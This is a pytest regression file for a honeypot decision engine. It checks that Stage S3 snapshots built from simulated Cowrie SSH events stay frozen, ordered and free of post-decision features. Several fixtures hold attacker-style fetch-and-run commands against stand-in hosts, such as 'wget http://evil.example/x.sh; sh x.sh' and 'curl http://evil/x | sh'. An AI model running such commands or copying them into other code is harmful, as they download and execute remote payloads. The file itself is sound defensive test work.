"""Sprint 6 regression & correctness tests for immutable Stage S3 decision snapshots."""

from __future__ import annotations

import concurrent.futures
import http.server
import json
import sqlite3
import threading
import urllib.error
import urllib.request
from pathlib import Path

import pytest

from gatekeeper.decision_api import DecisionEngine, GatekeeperClient, GatekeeperHTTPHandler, S3_SNAPSHOT_SCHEMA_VERSION
from gatekeeper.feature_extractor import SessionFeatureExtractor
from gatekeeper.policy import EscalationPolicy
from sensor.run_sensor import LifecycleBridge


def _base_handshake_events(session_id: str, src_ip: str = "203.0.113.55") -> list[dict]:
    return [
        {"eventid": "cowrie.session.connect", "session": session_id, "src_ip": src_ip, "timestamp": "2026-12-08T10:00:00Z"},
        {"eventid": "cowrie.client.version", "session": session_id, "version": "SSH-2.0-OpenSSH_8.9", "timestamp": "2026-12-08T10:00:01Z"},
        {"eventid": "cowrie.client.kex", "session": session_id, "kexAlgs": ["curve25519-sha256"], "timestamp": "2026-12-08T10:00:02Z"},
        {"eventid": "cowrie.login.success", "session": session_id, "username": "root", "timestamp": "2026-12-08T10:00:03Z"},
        {"eventid": "cowrie.client.size", "session": session_id, "width": 80, "height": 24, "timestamp": "2026-12-08T10:00:04Z"},
        {"eventid": "cowrie.session.params", "session": session_id, "channel": "session", "timestamp": "2026-12-08T10:00:05Z"},
    ]


def test_s3_snapshot_captures_only_decision_time_features_and_is_immutable_across_later_events(tmp_path: Path) -> None:
    """S3 snapshot freezes features at S3 trigger; later commands/params/transfers cannot alter it."""
    db_path = tmp_path / "gk.db"
    engine = DecisionEngine(db_path=db_path, salt=b"sprint6-salt")
    bridge = LifecycleBridge(client=engine, provenance="LAB")

    sid = "raw-cowrie-session-01"
    raw_ip = "203.0.113.77"
    for ev in _base_handshake_events(sid, src_ip=raw_ip):
        bridge.event(ev)

    snap = engine.get_s3_snapshot(sid)
    assert snap is not None
    assert snap["snapshot_version"] == S3_SNAPSHOT_SCHEMA_VERSION
    assert snap["event_seq"] == 6
    assert snap["boundary_event"] == "cowrie.session.params"
    assert snap["ordering_guarantee"] == "INTERNAL_MONOTONIC_SEQ"
    assert snap["features"]["cnt_session_params"] == 1
    assert snap["features"]["cnt_client_size"] == 1
    assert snap["features"]["has_pty"] == 1
    assert "cnt_command_input" not in snap["features"]
    assert "cnt_file_download" not in snap["features"]
    assert "s4_cmd1_has_chain" not in snap["features"]
    assert raw_ip not in json.dumps(snap)
    assert sid not in json.dumps(snap)

    # Later events: repeated session.params, commands, file downloads, and session close.
    for later_ev in (
        {"eventid": "cowrie.session.params", "session": sid, "timestamp": "2026-12-08T10:00:06Z"},
        {"eventid": "cowrie.session.params", "session": sid, "timestamp": "2026-12-08T10:00:07Z"},
        {"eventid": "cowrie.command.input", "session": sid, "input": "wget http://evil.example/x.sh; sh x.sh", "timestamp": "2026-12-08T10:00:08Z"},
        {"eventid": "cowrie.session.file_download", "session": sid, "timestamp": "2026-12-08T10:00:09Z"},
        {"eventid": "cowrie.session.closed", "session": sid, "timestamp": "2026-12-08T10:00:10Z"},
    ):
        bridge.event(later_ev)

    after_snap = engine.get_s3_snapshot(sid, include_outcome=True)
    assert after_snap is not None
    # Snapshot itself is identical and immutable.
    assert after_snap["features"] == snap["features"]
    assert after_snap["features"]["cnt_session_params"] == 1
    assert after_snap["event_seq"] == 6
    assert after_snap["decision_timestamp"] == snap["decision_timestamp"]
    # Outcome is persisted separately in s3_session_outcomes without mutating snapshot.
    assert after_snap["outcome"] is not None
    assert after_snap["outcome"]["value_label"] == 1
    assert after_snap["outcome"]["has_transfer"] == 1

    # DB-level trigger blocks SQL UPDATE on s3_decision_snapshots.
    with sqlite3.connect(db_path) as conn:
        with pytest.raises(sqlite3.IntegrityError, match="immutable"):
            conn.execute("UPDATE s3_decision_snapshots SET selected_tier = 'T3'")


def test_deterministic_event_ordering_and_duplicate_delivery_idempotency(tmp_path: Path) -> None:
    """Deterministic monotonic seq even with SENSOR_PREFIX_LOG unset; duplicate S3 events are idempotent."""
    db_path = tmp_path / "idempotent.db"
    engine = DecisionEngine(db_path=db_path, salt=b"sprint6-salt")

    # Seed budget slots so discretionary S3 escalation can execute cleanly.
    for i in range(12):
        engine.decide(session_id=f"seed_{i}", source_ip=f"198.51.100.{i + 10}", stage="S1")

    r1 = engine.decide(
        session_id="dup_sess",
        source_ip="203.0.113.88",
        stage="S3",
        features={"cnt_session_connect": 1, "cnt_login_success": 1, "has_pty": 1, "cnt_session_params": 1},
        event_seq=6,
        boundary_event="cowrie.session.params",
        ordering_guarantee="INTERNAL_MONOTONIC_SEQ",
    )
    assert r1["s3_snapshot"]["captured_now"] is True
    assert r1["s3_snapshot"]["event_seq"] == 6
    assert r1["s3_snapshot"]["features"]["cnt_session_params"] == 1

    # Duplicate / delayed S3 retry with inflated counter must NOT create a new row or alter features.
    r2 = engine.decide(
        session_id="dup_sess",
        source_ip="203.0.113.88",
        stage="S3",
        features={"cnt_session_connect": 1, "cnt_login_success": 1, "has_pty": 1, "cnt_session_params": 9},
        event_seq=12,
        boundary_event="cowrie.session.params",
        ordering_guarantee="INTERNAL_MONOTONIC_SEQ",
    )
    assert r2["s3_snapshot"]["captured_now"] is False
    assert r2["s3_snapshot"]["event_seq"] == 6
    assert r2["s3_snapshot"]["features"]["cnt_session_params"] == 1

    with sqlite3.connect(db_path) as conn:
        count = conn.execute("SELECT COUNT(*) FROM s3_decision_snapshots").fetchone()[0]
    assert count == 1


def test_extractor_concurrent_contamination_impossible(tmp_path: Path) -> None:
    """Concurrent late events arriving alongside S3 capture cannot mix into frozen S3 snapshot."""
    db_path = tmp_path / "concurrent.db"
    engine = DecisionEngine(db_path=db_path, salt=b"sprint6-salt")
    bridge = LifecycleBridge(client=engine, provenance="LAB")

    sid = "concurrent-sess"
    for ev in _base_handshake_events(sid)[:-1]:  # up to client.size (seq 5)
        bridge.event(ev)

    errors: list[Exception] = []

    def send_params() -> None:
        try:
            bridge.event({"eventid": "cowrie.session.params", "session": sid, "timestamp": "2026-12-08T10:00:05Z"})
        except Exception as exc:
            errors.append(exc)

    def flood_late_events() -> None:
        try:
            for i in range(25):
                bridge.event({"eventid": "cowrie.command.input", "session": sid, "input": f"ls {i}"})
                bridge.event({"eventid": "cowrie.session.params", "session": sid})
        except Exception as exc:
            errors.append(exc)

    with concurrent.futures.ThreadPoolExecutor(max_workers=2) as pool:
        f1 = pool.submit(send_params)
        f2 = pool.submit(flood_late_events)
        f1.result()
        f2.result()

    assert not errors
    snap = engine.get_s3_snapshot(sid)
    assert snap is not None
    # Note: either send_params fired before flood (cnt_session_params=1) or after some flood params (<=26),
    # MUST equal extractor's exact event count at its own event_seq and NEVER include command features!
    assert "cnt_command_input" not in snap["features"]
    assert snap["event_seq"] >= 6
    assert snap["features"]["cnt_session_params"] >= 1
    assert snap["ordering_guarantee"] == "INTERNAL_MONOTONIC_SEQ"

    # Also test SessionFeatureExtractor direct lock safety: snapshot stays frozen even under concurrent ingest.
    ext = SessionFeatureExtractor()
    for ev in _base_handshake_events("direct-ext"):
        ext.ingest_event(ev)
    frozen = ext.capture_s3_snapshot("cowrie.session.params")
    for _ in range(20):
        ext.ingest_event({"eventid": "cowrie.session.params", "session": "direct-ext"})
        ext.ingest_event({"eventid": "cowrie.command.input", "session": "direct-ext", "input": "id"})
    assert ext.capture_s3_snapshot("cowrie.session.params") == frozen
    assert frozen["event_seq"] == 6
    assert frozen["features"]["cnt_session_params"] == 1


def test_missing_or_invalid_sequence_fails_safely(tmp_path: Path) -> None:
    """Missing sequence explicitly marks ORDERING_UNVERIFIED; invalid seq fails cheap without writing snapshot."""
    db_path = tmp_path / "seq_fail.db"
    engine = DecisionEngine(db_path=db_path, salt=b"sprint6-salt")

    # Missing sequence: decision still works safely, explicitly flagged ORDERING_UNVERIFIED.
    res_unverified = engine.decide(
        session_id="no_seq_sess",
        source_ip="203.0.113.10",
        stage="S3",
        features={"cnt_login_success": 1, "cnt_session_params": 1},
    )
    assert res_unverified["fail_cheap"] is False
    assert res_unverified["s3_snapshot"]["event_seq"] is None
    assert res_unverified["s3_snapshot"]["ordering_guarantee"] == "ORDERING_UNVERIFIED"

    # Invalid explicit sequence values must fail-cheap and NOT write corrupt snapshot rows.
    for bad_seq in (0, -3, "not-an-int", True):
        res_bad = engine.decide(
            session_id=f"bad_seq_{bad_seq}",
            source_ip="203.0.113.11",
            stage="S3",
            features={"cnt_login_success": 1, "has_pty": 1},
            current_tier="T1",
            event_seq=bad_seq,  # type: ignore[arg-type]
        )
        assert res_bad["fail_cheap"] is True
        assert res_bad["tier"] == "T1"
        assert res_bad["decision_reason"] == "fail_cheap_invalid_event_seq"
        assert engine.get_s3_snapshot(f"bad_seq_{bad_seq}") is None

    # Extractor rejects corrupt external seq values by flagging ORDERING_UNVERIFIED.
    ext = SessionFeatureExtractor()
    ext.ingest_event({"eventid": "cowrie.session.connect", "session": "s", "seq": 5})
    ext.ingest_event({"eventid": "cowrie.session.params", "session": "s", "seq": 1})  # out-of-order regression
    snap = ext.capture_s3_snapshot("cowrie.session.params")
    assert snap["ordering_guarantee"] == "ORDERING_UNVERIFIED"

    # Extractor refuses to fabricate an S3 snapshot if commands arrived before any S3 boundary.
    ext_late = SessionFeatureExtractor()
    ext_late.ingest_event({"eventid": "cowrie.session.connect", "session": "s_late"})
    ext_late.ingest_event({"eventid": "cowrie.command.input", "session": "s_late", "input": "id"})
    ext_late.ingest_event({"eventid": "cowrie.session.params", "session": "s_late"})
    assert ext_late.capture_s3_snapshot("cowrie.session.params") is None
    assert ext_late.get_missing_s3_reason() == "post_command_before_s3_boundary"

    # Extractor also refuses to promote a staged fallback snapshot after command execution.
    ext_late_fb = SessionFeatureExtractor()
    ext_late_fb.ingest_event({"eventid": "cowrie.session.connect", "session": "s_late_fb"})
    ext_late_fb.ingest_event({"eventid": "cowrie.login.success", "session": "s_late_fb"})
    ext_late_fb.ingest_event({"eventid": "cowrie.client.size", "session": "s_late_fb", "width": 80, "height": 24})
    ext_late_fb.ingest_event({"eventid": "cowrie.command.input", "session": "s_late_fb", "input": "id"})
    assert ext_late_fb.consume_s3_fallback_snapshot() is None
    assert ext_late_fb.get_missing_s3_reason() == "post_command_before_s3_boundary"

    # External HTTP/API caller passing event_seq without trusted ordering_guarantee cannot forge INTERNAL_MONOTONIC_SEQ.
    ext_untrusted = engine.decide(
        session_id="untrusted_seq_caller",
        source_ip="203.0.113.12",
        stage="S3",
        features={"login_success": 1, "s3_session_params": 1},
        event_seq=4,
    )
    assert ext_untrusted["s3_snapshot"]["ordering_guarantee"] == "ORDERING_UNVERIFIED"
    # Canonical S3 keys are resolved alongside safe aliases so snapshot matches exact scored vector.
    assert ext_untrusted["s3_snapshot"]["features"]["cnt_login_success"] == 1.0
    assert ext_untrusted["s3_snapshot"]["features"]["cnt_session_params"] == 1.0


def test_snapshot_persists_across_restart_and_http_service(tmp_path: Path) -> None:
    """Snapshots & separate outcomes survive DB reopen / HTTP lifecycle cleanly."""
    db_path = tmp_path / "restart.db"
    engine = DecisionEngine(db_path=db_path, salt=b"restart-salt")

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), GatekeeperHTTPHandler)
    server.decision_engine = engine  # type: ignore[attr-defined]
    port = server.server_port
    th = threading.Thread(target=server.serve_forever, daemon=True)
    th.start()

    try:
        client = GatekeeperClient(base_url=f"http://127.0.0.1:{port}", timeout=2.0)
        bridge = LifecycleBridge(client=client, provenance="LAB")
        for ev in _base_handshake_events("http-persist-1", src_ip="203.0.113.99"):
            bridge.event(ev)
        bridge.event({"eventid": "cowrie.command.input", "session": "http-persist-1", "input": "uname -a"})
        bridge.event({"eventid": "cowrie.session.closed", "session": "http-persist-1"})
    except urllib.error.URLError as exc:
        if "10013" in str(exc) or "forbidden by its access permissions" in str(exc):
            pytest.skip(f"Ephemeral HTTP loopback restricted: {exc}")
        raise
    finally:
        server.shutdown()
        server.server_close()
        th.join()

    # Simulate application restart with new DecisionEngine instance over the same SQLite DB & salt.
    restarted = DecisionEngine(db_path=db_path, salt=b"restart-salt")
    rows = restarted.list_s3_snapshots(provenance="LAB", include_outcomes=True)
    assert len(rows) == 1
    assert rows[0]["event_seq"] == 6
    assert rows[0]["ordering_guarantee"] == "INTERNAL_MONOTONIC_SEQ"
    assert rows[0]["features"]["cnt_session_params"] == 1
    assert "cnt_command_input" not in rows[0]["features"]
    assert rows[0]["outcome"] is not None
    assert rows[0]["outcome"]["value_label"] == 0
    assert rows[0]["outcome"]["cmd_count"] == 1


def test_existing_default_and_lab_policies_preserved_with_snapshots(tmp_path: Path) -> None:
    """Snapshot instrumentation preserves DEFAULT uncorroborated ML guard and LAB PTY escalation."""
    def_engine = DecisionEngine(db_path=tmp_path / "def.db", salt=b"pol-salt", lab_mode=False)
    for i in range(15):
        def_engine.decide(session_id=f"s_{i}", source_ip=f"198.51.100.{i + 1}", stage="S1")

    # DEFAULT mode: uncorroborated S3 remains T1 despite ML score; snapshot records tier=T1.
    def_res = def_engine.decide(
        session_id="bot_s3",
        source_ip="203.0.113.120",
        stage="S3",
        features={"cnt_login_success": 1, "cnt_session_params": 0, "has_pty": 0},
        event_seq=4,
        boundary_event="cowrie.session.params",
    )
    assert def_res["tier"] == "T1"
    assert def_res["decision_reason"] == "s3_held_t1_uncorroborated_ml"
    assert def_res["s3_snapshot"]["selected_tier"] == "T1"

    # LAB mode: PTY escalates to T2 and snapshot preserves LAB tier & mechanism score source.
    lab_policy = EscalationPolicy(config_path=Path(__file__).resolve().parent.parent / "config" / "policy_lab.yaml")
    lab_engine = DecisionEngine(db_path=tmp_path / "lab.db", salt=b"pol-salt", policy=lab_policy, lab_mode=True)
    lab_res = lab_engine.decide(
        session_id="lab_s3",
        source_ip="203.0.113.121",
        stage="S3",
        features={"cnt_login_success": 1, "has_pty": 1, "cnt_session_params": 1},
        event_seq=6,
        boundary_event="cowrie.session.params",
        provenance="LAB",
    )
    assert lab_res["tier"] == "T2"
    assert lab_res["score_source"] == "lab_pty_mechanism"
    assert lab_res["s3_snapshot"]["selected_tier"] == "T2"


def test_s3_fallback_boundary_for_sessions_missing_session_params(tmp_path: Path) -> None:
    """Sessions missing cowrie.session.params safely fall back to pre-command client.size/client.var once."""
    db_path = tmp_path / "fallback.db"
    engine = DecisionEngine(db_path=db_path, salt=b"s61-salt")
    bridge = LifecycleBridge(client=engine, provenance="LAB")

    # Case 1: Empirical Cowrie pattern (auth -> client.size -> closed, no session.params).
    sid1 = "fallback-close-only"
    for ev in (
        {"eventid": "cowrie.session.connect", "session": sid1, "src_ip": "203.0.113.201", "timestamp": "2026-12-08T11:00:00Z"},
        {"eventid": "cowrie.client.version", "session": sid1, "version": "SSH-2.0-OpenSSH_8.9", "timestamp": "2026-12-08T11:00:01Z"},
        {"eventid": "cowrie.client.kex", "session": sid1, "kexAlgs": ["curve25519-sha256"], "timestamp": "2026-12-08T11:00:02Z"},
        {"eventid": "cowrie.login.success", "session": sid1, "username": "root", "timestamp": "2026-12-08T11:00:03Z"},
        {"eventid": "cowrie.client.size", "session": sid1, "width": 120, "height": 40, "timestamp": "2026-12-08T11:00:04Z"},
        {"eventid": "cowrie.session.closed", "session": sid1, "timestamp": "2026-12-08T11:00:05Z"},
    ):
        bridge.event(ev)

    snap1 = engine.get_s3_snapshot(sid1, include_outcome=True)
    assert snap1 is not None
    assert snap1["boundary_event"] == "cowrie.client.size"
    assert snap1["event_seq"] == 5
    assert snap1["ordering_guarantee"] == "INTERNAL_MONOTONIC_SEQ"
    assert snap1["features"]["cnt_client_size"] == 1
    assert snap1["features"]["cnt_session_params"] == 0
    assert snap1["features"]["has_pty"] == 1
    assert snap1["outcome"] is not None
    assert snap1["outcome"]["s3_snapshot_status"] == "CAPTURED"

    # Case 2: client.size + client.var followed directly by command.input (before any session.params).
    sid2 = "fallback-before-cmd"
    for ev in (
        {"eventid": "cowrie.session.connect", "session": sid2, "src_ip": "203.0.113.202", "timestamp": "2026-12-08T11:01:00Z"},
        {"eventid": "cowrie.client.version", "session": sid2, "version": "SSH-2.0-OpenSSH_8.9", "timestamp": "2026-12-08T11:01:01Z"},
        {"eventid": "cowrie.client.kex", "session": sid2, "kexAlgs": ["curve25519-sha256"], "timestamp": "2026-12-08T11:01:02Z"},
        {"eventid": "cowrie.login.success", "session": sid2, "username": "root", "timestamp": "2026-12-08T11:01:03Z"},
        {"eventid": "cowrie.client.size", "session": sid2, "width": 80, "height": 24, "timestamp": "2026-12-08T11:01:04Z"},
        {"eventid": "cowrie.client.var", "session": sid2, "name": "TERM", "value": "xterm", "timestamp": "2026-12-08T11:01:05Z"},
        {"eventid": "cowrie.command.input", "session": sid2, "input": "uname -a", "timestamp": "2026-12-08T11:01:06Z"},
        {"eventid": "cowrie.session.params", "session": sid2, "timestamp": "2026-12-08T11:01:07Z"},
        {"eventid": "cowrie.session.closed", "session": sid2, "timestamp": "2026-12-08T11:01:08Z"},
    ):
        bridge.event(ev)

    snap2 = engine.get_s3_snapshot(sid2, include_outcome=True)
    assert snap2 is not None
    # S3 evaluated strictly before command.input at pre-command event_seq=6 (client.var).
    assert snap2["boundary_event"] == "cowrie.client.var"
    assert snap2["event_seq"] == 6
    assert snap2["features"]["cnt_client_size"] == 1
    assert snap2["features"]["cnt_client_var"] == 1
    assert snap2["features"]["cnt_session_params"] == 0
    assert "cnt_command_input" not in snap2["features"]
    with sqlite3.connect(db_path) as conn:
        # Strict single canonical snapshot per session; decision_log evaluated S3 before S4.
        stages = [
            r[0]
            for r in conn.execute(
                "SELECT stage FROM decision_log WHERE session_id = ? ORDER BY id ASC",
                (sid2,),
            ).fetchall()
        ]
        cnt = conn.execute("SELECT COUNT(*) FROM s3_decision_snapshots").fetchone()[0]
    assert cnt == 2
    assert stages.index("S3") < stages.index("S4")


def test_missing_s3_boundary_recorded_cleanly_without_fabricating_snapshot(tmp_path: Path) -> None:
    """Commands or close without a valid S3 boundary never fabricate S3 snapshots and record MISSING_S3_BOUNDARY."""
    db_path = tmp_path / "missing_s3.db"
    engine = DecisionEngine(db_path=db_path, salt=b"s61-salt")
    bridge = LifecycleBridge(client=engine, provenance="LAB")

    # 1. Command arrives immediately after auth with no client.size / client.var / session.params,
    #    followed by late session.params after command.
    sid_cmd = "no-s3-before-cmd"
    for ev in (
        {"eventid": "cowrie.session.connect", "session": sid_cmd, "src_ip": "203.0.113.210", "timestamp": "2026-12-08T12:00:00Z"},
        {"eventid": "cowrie.client.version", "session": sid_cmd, "version": "SSH-2.0-Go", "timestamp": "2026-12-08T12:00:01Z"},
        {"eventid": "cowrie.login.success", "session": sid_cmd, "username": "root", "timestamp": "2026-12-08T12:00:02Z"},
        {"eventid": "cowrie.command.input", "session": sid_cmd, "input": "wget http://bad/payload", "timestamp": "2026-12-08T12:00:03Z"},
        {"eventid": "cowrie.session.params", "session": sid_cmd, "timestamp": "2026-12-08T12:00:04Z"},
        {"eventid": "cowrie.session.closed", "session": sid_cmd, "timestamp": "2026-12-08T12:00:05Z"},
    ):
        bridge.event(ev)

    assert engine.get_s3_snapshot(sid_cmd) is None
    out_cmd = engine.get_s3_outcome(sid_cmd)
    assert out_cmd is not None
    assert out_cmd["s3_snapshot_status"] == "MISSING_S3_BOUNDARY"
    assert out_cmd["missing_reason"] == "command_before_s3_boundary"
    assert out_cmd["cmd_count"] == 1

    # 2. Direct-TCPIP-only session after auth (real Cowrie pattern: login.success -> direct-tcpip -> closed).
    sid_tcpip = "direct-tcpip-only"
    for ev in (
        {"eventid": "cowrie.session.connect", "session": sid_tcpip, "src_ip": "203.0.113.211", "timestamp": "2026-12-08T12:01:00Z"},
        {"eventid": "cowrie.login.success", "session": sid_tcpip, "username": "root", "timestamp": "2026-12-08T12:01:01Z"},
        {"eventid": "cowrie.direct-tcpip.request", "session": sid_tcpip, "timestamp": "2026-12-08T12:01:02Z"},
        {"eventid": "cowrie.session.closed", "session": sid_tcpip, "timestamp": "2026-12-08T12:01:03Z"},
    ):
        bridge.event(ev)

    assert engine.get_s3_snapshot(sid_tcpip) is None
    out_tcpip = engine.get_s3_outcome(sid_tcpip)
    assert out_tcpip is not None
    assert out_tcpip["s3_snapshot_status"] == "MISSING_S3_BOUNDARY"
    assert out_tcpip["missing_reason"] == "no_s3_boundary_before_close"
    assert out_tcpip["has_tcpip"] == 1
    assert out_tcpip["value_label"] == 1

    missing_rows = engine.list_missing_s3_snapshots()
    assert len(missing_rows) == 2

    # 3. Pre-auth failed login close never reached S3 and must NOT appear as MISSING_S3_BOUNDARY.
    sid_preauth = "preauth-closed"
    for ev in (
        {"eventid": "cowrie.session.connect", "session": sid_preauth, "src_ip": "203.0.113.212"},
        {"eventid": "cowrie.login.failed", "session": sid_preauth, "username": "admin"},
        {"eventid": "cowrie.session.closed", "session": sid_preauth},
    ):
        bridge.event(ev)
    assert engine.get_s3_snapshot(sid_preauth) is None
    out_preauth = engine.get_s3_outcome(sid_preauth)
    assert out_preauth is not None
    assert out_preauth["s3_snapshot_status"] == "UNSET"


def test_s3_scoring_and_snapshot_canonical_consistency_rejects_post_decision_fields(tmp_path: Path) -> None:
    """Stage S3 scoring, corroboration, and persisted snapshots use the identical canonical S3 feature set."""
    # Seed budget slots on both clean and contaminated engines.
    clean_engine = DecisionEngine(db_path=tmp_path / "clean.db", salt=b"cons-salt", lab_mode=False)
    dirty_engine = DecisionEngine(db_path=tmp_path / "dirty.db", salt=b"cons-salt", lab_mode=False)
    for eng in (clean_engine, dirty_engine):
        for i in range(15):
            eng.decide(session_id=f"seed_{i}", source_ip=f"198.51.100.{i + 20}", stage="S1")

    base_s3_feats = {
        "cnt_session_connect": 1,
        "cnt_client_version": 1,
        "cnt_client_kex": 1,
        "cnt_login_success": 1,
        "cnt_session_params": 1,
        "has_pty": 0,
    }
    polluted_s3_feats = {
        **base_s3_feats,
        # Future-stage / post-decision fields supplied by an external caller at S3:
        "cnt_file_download": 3,
        "cnt_file_upload": 2,
        "cnt_direct_tcpip_request": 1,
        "cnt_command_input": 10,
        "session_command_count": 10,
        "chaining_ops_count": 4,
        "s4_cmd1_len": 42,
        "s5_cmd_count": 3,
        "commands": ["curl http://evil/x | sh"],
        "arbitrary_extra_feature": 999,
    }

    res_clean = clean_engine.decide(
        session_id="s3-cons",
        source_ip="203.0.113.230",
        stage="S3",
        features=base_s3_feats,
        event_seq=5,
        boundary_event="cowrie.session.params",
        ordering_guarantee="INTERNAL_MONOTONIC_SEQ",
    )
    res_dirty = dirty_engine.decide(
        session_id="s3-cons",
        source_ip="203.0.113.230",
        stage="S3",
        features=polluted_s3_feats,
        event_seq=5,
        boundary_event="cowrie.session.params",
        ordering_guarantee="INTERNAL_MONOTONIC_SEQ",
    )

    assert res_dirty["score"] == res_clean["score"]
    assert res_dirty["tier"] == "T1"
    assert res_dirty["tier"] == res_clean["tier"]
    assert res_dirty["decision_reason"] == "s3_held_t1_uncorroborated_ml"
    assert res_dirty["s3_snapshot"]["features"] == res_clean["s3_snapshot"]["features"]
    for forbidden in (
        "cnt_file_download",
        "cnt_file_upload",
        "cnt_direct_tcpip_request",
        "cnt_command_input",
        "session_command_count",
        "chaining_ops_count",
        "s4_cmd1_len",
        "s5_cmd_count",
        "commands",
        "arbitrary_extra_feature",
    ):
        assert forbidden not in res_dirty["s3_snapshot"]["features"]

    # Also verify heuristic fallback (model=None) ignores post-decision transfer/direct-TCPIP fields at S3.
    heur_engine = DecisionEngine(db_path=tmp_path / "heur.db", salt=b"cons-salt", model_path=tmp_path / "nonexistent.json")
    assert heur_engine.model is None
    heur_score, heur_src, _ = heur_engine.score_features("S3", polluted_s3_feats)
    assert heur_src == "rule_r6_failed_logins"
    assert heur_score < 0.50

    # Verify HTTP service also supports /record_s3_missing cleanly.
    http_engine = DecisionEngine(db_path=tmp_path / "http_miss.db", salt=b"s61-http")
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), GatekeeperHTTPHandler)
    server.decision_engine = http_engine  # type: ignore[attr-defined]
    port = server.server_port
    th = threading.Thread(target=server.serve_forever, daemon=True)
    th.start()
    try:
        client = GatekeeperClient(base_url=f"http://127.0.0.1:{port}", timeout=2.0)
        bridge = LifecycleBridge(client=client, provenance="LAB")
        for ev in (
            {"eventid": "cowrie.session.connect", "session": "http-miss-1", "src_ip": "203.0.113.240"},
            {"eventid": "cowrie.login.success", "session": "http-miss-1", "username": "root"},
            {"eventid": "cowrie.command.input", "session": "http-miss-1", "input": "id"},
            {"eventid": "cowrie.session.closed", "session": "http-miss-1"},
        ):
            bridge.event(ev)
    except urllib.error.URLError as exc:
        if "10013" in str(exc) or "forbidden by its access permissions" in str(exc):
            pytest.skip(f"Ephemeral HTTP loopback restricted: {exc}")
        raise
    finally:
        server.shutdown()
        server.server_close()
        th.join()

    assert http_engine.get_s3_snapshot("http-miss-1") is None
    miss_out = http_engine.get_s3_outcome("http-miss-1")
    assert miss_out is not None
    assert miss_out["s3_snapshot_status"] == "MISSING_S3_BOUNDARY"
    assert miss_out["missing_reason"] == "command_before_s3_boundary"
